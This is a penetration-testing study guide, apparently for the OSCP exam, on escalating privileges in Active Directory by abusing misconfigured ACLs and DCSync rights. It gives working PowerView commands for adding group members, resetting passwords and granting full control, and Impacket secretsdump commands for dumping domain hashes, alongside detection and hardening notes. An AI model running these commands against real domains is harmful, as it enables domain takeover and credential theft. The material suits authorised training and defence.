# Active Directory ACLs & Permissions Abuse

**Difficulty**: Advanced  
**Prerequisites**: [Active Directory Fundamentals](01-ad-fundamentals.md), [AD Enumeration](02-ad-enumeration.md)  
**Estimated Study Time**: 4 hours  

### OSCP Relevance
1. **Is this tested on the OSCP exam?** Yes, critical. Many OSCP+ AD sets rely on abusing Access Control Lists (ACLs) to escalate privileges from a standard user to Domain Admin.
2. **What exam phase does this apply to?** Privilege escalation and lateral movement.
3. **Typical point value / pass impact?** Direct pathway to the 20-point Domain Controller compromise.
4. **Common exam failure modes?** Failing to inspect object permissions, not knowing how to execute a DCSync, or getting blocked by lack of `ForceChangePassword` syntax knowledge.

---

## Learning Objectives
1. Differentiate between Discretionary Access Control Lists (DACLs), Access Control Entries (ACEs), and SACLs.
2. Identify high-risk permissions: `GenericAll`, `GenericWrite`, `WriteDacl`, `WriteOwner`, `ForceChangePassword`.
3. Execute privilege escalation attacks exploiting abused DACLs using PowerView and Impacket.
4. Understand DCSync mechanics (`DS-Replication-Get-Changes-All`) and credential extraction.

---

## 1. Conceptual Overview
Active Directory uses Discretionary Access Control Lists (DACLs) to govern which security principals (users, groups, computers) can view or modify specific objects and their attributes. A DACL consists of multiple Access Control Entries (ACEs). When permissions are misconfigured—such as granting a helpdesk group `GenericAll` over a Domain Admin account or delegating `DCSync` rights to a service account—attackers can manipulate target objects directly to escalate privileges across the domain.

```
+-----------------------------------------------------------+
| Active Directory DACL Abuse Pathway                      |
|                                                           |
| [Attacker: Low-Priv User 'jdoe']                          |
|                    |                                      |
|                    | (Has 'GenericAll' over Group 'IT-Ops')|
|                    v                                      |
| [Add 'jdoe' to Group 'IT-Ops']                            |
|                    |                                      |
|                    | (Group 'IT-Ops' has 'WriteDacl'      |
|                    |  over User 'AdminBob')               |
|                    v                                      |
| [Modify DACL to grant 'ForceChangePassword' on 'AdminBob']|
|                    |                                      |
|                    | (Reset 'AdminBob' Password)          |
|                    v                                      |
| [Account 'AdminBob' has 'DCSync' rights on Domain Root]   |
|                    |                                      |
|                    v                                      |
| [Execute DCSync -> Extract KRBTGT Hash -> Domain Admin!]  |
+-----------------------------------------------------------+
```

## 2. Technical Deep-Dive & Architecture
### Dangerous Active Directory Rights
* **`GenericAll`**: Full control over the target object. Can modify group memberships, reset passwords, change attributes, or alter object ownership.
* **`GenericWrite`**: Ability to write to all attributes on the target object, including `scriptPath`, `servicePrincipalName`, or group membership lists.
* **`WriteDacl`**: Ability to modify the object's DACL. An attacker grants themselves `GenericAll` or `ForceChangePassword`.
* **`WriteOwner`**: Ability to change the owner of the object to themselves, subsequently allowing DACL modification.
* **`ForceChangePassword` (User-Force-Change-Password Extended Right)**: Ability to reset the target user's password without knowing their current password.
* **`DS-Replication-Get-Changes-All` & `DS-Replication-Get-Changes` (DCSync)**:
  * Rights normally reserved for Domain Controllers to synchronize directory data.
  * A user with these two extended rights can simulate a DC using the Directory Replication Service Remote Protocol (MS-DRSR) and request password hashes directly from the KDC.

## 3. Hands-on Commands & Syntax
### Abusing ACLs with PowerView
```powershell
# Find interesting permissions for current user
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match "GenericAll|WriteProperty"}

# Abuse GenericAll over a Group: Add current user to group
Add-DomainGroupMember -Identity "IT-Admins" -Members "jdoe"

# Abuse GenericAll or ForceChangePassword over a User: Reset password
Set-DomainUserPassword -Identity "TargetAdmin" -AccountPassword (ConvertTo-SecureString "NewP@ssw0rd123!" -AsPlainText -Force)

# Abuse WriteDacl over an Object: Grant yourself GenericAll
Add-DomainObjectAcl -TargetIdentity "TargetAdmin" -PrincipalIdentity "jdoe" -Rights All
```

### Executing DCSync with Impacket (`secretsdump.py`)
```bash
# If user has DCSync permissions, extract all domain hashes remotely
impacket-secretsdump corp.local/adminbob:'NewP@ssw0rd123!'@192.168.50.70 -just-dc

# Extract only the KRBTGT account hash
impacket-secretsdump corp.local/adminbob:'NewP@ssw0rd123!'@192.168.50.70 -just-dc-user krbtgt
```

## 4. Tool Walkthroughs & Options
* **BloodHound**: Visual graph engine. Selecting a node and clicking "Node Info" -> "Inbound Object Control" reveals all direct and indirect rights held over that object.
* **PowerView**: Granular cmdlets for discovering and manipulating ACEs directly via LDAP.
* **Impacket `secretsdump.py`**: The definitive standard for performing DCSync operations over MS-DRSR.

## 5. Step-by-Step Practical Workflow
1. Collect domain permissions via BloodHound or PowerView.
2. In BloodHound, run queries: "Find Shortest Paths to Domain Admin" and "Shortest Path from Owned Principals".
3. Check edges:
   * If edge is `MemberOf`: Group membership exists.
   * If edge is `GenericAll` / `WriteDacl`: Manipulate DACL or reset password.
   * If edge is `DCSync`: Immediately execute `secretsdump.py`.
4. Validate elevated access via `net group "Domain Admins" /domain` or SMB access to DC.

## 6. Common Pitfalls & Defense Evasion
* *Resetting Passwords Blindly*: Changing a live production user's password breaks running services and alerts users. Only use password resets if no other lateral pathway exists.
* *AdminSDHolder Overwrite*: Objects in protected groups have their ACLs reset every 60 minutes by the `SDProp` process, overwriting custom ACEs.

## 7. Detection & Mitigation
* Event ID 4662: An operation was performed on an object (Access Mask: `Control Access`, Access: `DS-Replication-Get-Changes-All`).
* Monitor directory service replication requests originating from non-DC IP addresses.

## 8. Hardening & Best Practices
* Restrict replication permissions strictly to Domain Controller computer accounts.
* Eliminate delegation loops and excessive administrative rights granted to non-admin security groups.

## 9. OSCP Exam Practical Tips & Time Management
* If BloodHound shows a `DCSync` edge pointing to a user you own, your AD journey is essentially finished: run `secretsdump.py -just-dc` to retrieve the Administrator NTLM hash and pass-the-hash to the DC.
* Always check if you have `GenericAll` on groups before attempting difficult exploits.

## 10. Exercises & Practice Scenarios
* In a test environment, grant a standard user `GenericAll` over a privileged group. Practice adding yourself using PowerView.

## 11. Real-World Penetration Testing Context
ACL misconfigurations represent the most pervasive and resilient form of technical debt in mature Active Directory deployments, frequently surviving OS upgrades and security tooling.

## 12. Edge Cases & Advanced Scenarios
* Active Directory Certificate Services (AD CS) ESC1/ESC8 abuse via misconfigured template ACLs.
* Shadow Credentials / `msDS-KeyCredentialLink` manipulation.
* > ⚠️ This topic requires additional research beyond raw source CS.txt. See SpecterOps Certified Pre-Owned research.

## 13. Cheatsheet / Quick Reference Table
| ACL Right | Offensive Abuse Action | Execution Tool |
| :--- | :--- | :--- |
| **GenericAll (Group)** | Add user to group | `Add-DomainGroupMember` |
| **GenericAll (User)** | Reset user password | `Set-DomainUserPassword` |
| **WriteDacl** | Grant caller full control | `Add-DomainObjectAcl` |
| **DCSync** | Dump all domain hashes | `secretsdump.py -just-dc` |

## 14. Troubleshooting Flowchart
```
[ACL Abuse Path]
        |
   Edge Identified in BloodHound
   /             |              \
[GenericAll]  [WriteDacl]    [DCSync]
    |             |             |
Reset Pass    Grant All     secretsdump.py
or AddMember  Permissions   -just-dc
```

---

## Sources & Further Reading
* [SpecterOps: BloodHound GUI & Attack Path Management](https://bloodhound.readthedocs.io/)
* [Active Directory Access Control Lists Technical Overview](https://learn.microsoft.com/en-us/windows/win32/ad/access-control-in-active-directory-domain-services)
* [DCSync Attack Explained (Sean Metcalf)](https://adsecurity.org/?p=1729)
